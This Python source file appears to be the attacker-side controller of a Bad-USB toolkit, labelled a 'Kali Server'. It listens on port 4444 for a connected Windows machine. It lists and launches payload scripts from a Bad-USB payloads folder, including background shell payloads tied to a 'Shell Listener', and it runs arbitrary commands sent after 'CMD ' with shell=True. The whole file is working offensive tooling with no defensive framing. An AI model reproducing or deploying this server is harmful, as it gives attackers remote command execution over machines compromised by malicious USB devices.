import socket
import subprocess
import threading
import os

HOST = "0.0.0.0"
PORT = 4444
REPO_DIR = "/tmp/Bad-USB"
PAYLOAD_DIR = os.path.join(REPO_DIR, "payloads")
END_MARKER = b"<<<END_OF_OUTPUT>>>"

def send_response(conn, text):
    conn.sendall(text.encode() + END_MARKER)

def list_payloads():
    try:
        return sorted([f for f in os.listdir(PAYLOAD_DIR) if f.endswith(".sh")])
    except:
        return []

def handle_client(conn, addr):
    print(f"[+] Windows connected: {addr[0]}:{addr[1]}")
    try:
        send_response(conn, "SCRIPTS:" + ",".join(list_payloads()))
        while True:
            data = conn.recv(8192)
            if not data: break
            line = data.decode(errors="ignore").strip()
            if not line: continue
            print(f"[>] {line}")

            if line == "EXIT":
                send_response(conn, "[*] Bye")
                break
                
            elif line == "REFRESH":
                send_response(conn, "SCRIPTS:" + ",".join(list_payloads()))
                
            elif line.startswith("RUN "):
                script = line[4:].strip()
                path = os.path.join(PAYLOAD_DIR, script)
                if not os.path.exists(path):
                    send_response(conn, f"[!] Script not found: {script}")
                else:
                    # لو السكريبت بتاع الشل، شغله في الخلفية عشان ميعملش بلوك
                    if "shell" in script:
                        subprocess.Popen(f"bash {path}", shell=True, stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)
                        send_response(conn, f"[*] Launched {script} in background. Check Shell Listener tab.")
                    else:
                        # للسكريبتات التانية، اقرأ الـ output أول بأول
                        send_response(conn, f"[*] Running {script}...\n")
                        process = subprocess.Popen(f"bash {path}", shell=True, stdout=subprocess.PIPE, stderr=subprocess.STDOUT, text=True)
                        for output_line in iter(process.stdout.readline, ""):
                            send_response(conn, output_line)
                        process.wait()
                        send_response(conn, "[+] Script finished.\n")

            elif line.startswith("CMD "):
                cmd = line[4:].strip()
                try:
                    r = subprocess.run(cmd, shell=True, capture_output=True, text=True, timeout=60)
                    out = r.stdout + r.stderr
                    if not out.strip():
                        out = "[+] Command executed (no output)\n"
                    send_response(conn, out)
                except Exception as e:
                    send_response(conn, f"[!] Error: {e}\n")
            else:
                send_response(conn, "[!] Unknown.")
    except Exception as e:
        print(f"[-] Error: {e}")
    finally:
        conn.close()
        print(f"[-] Disconnected: {addr}")

def main():
    s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
    s.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
    s.bind((HOST, PORT))
    s.listen(1)
    print(f"[*] Kali Server listening on {HOST}:{PORT}")
    while True:
        conn, addr = s.accept()
        threading.Thread(target=handle_client, args=(conn, addr), daemon=True).start()

if __name__ == "__main__":
    main()
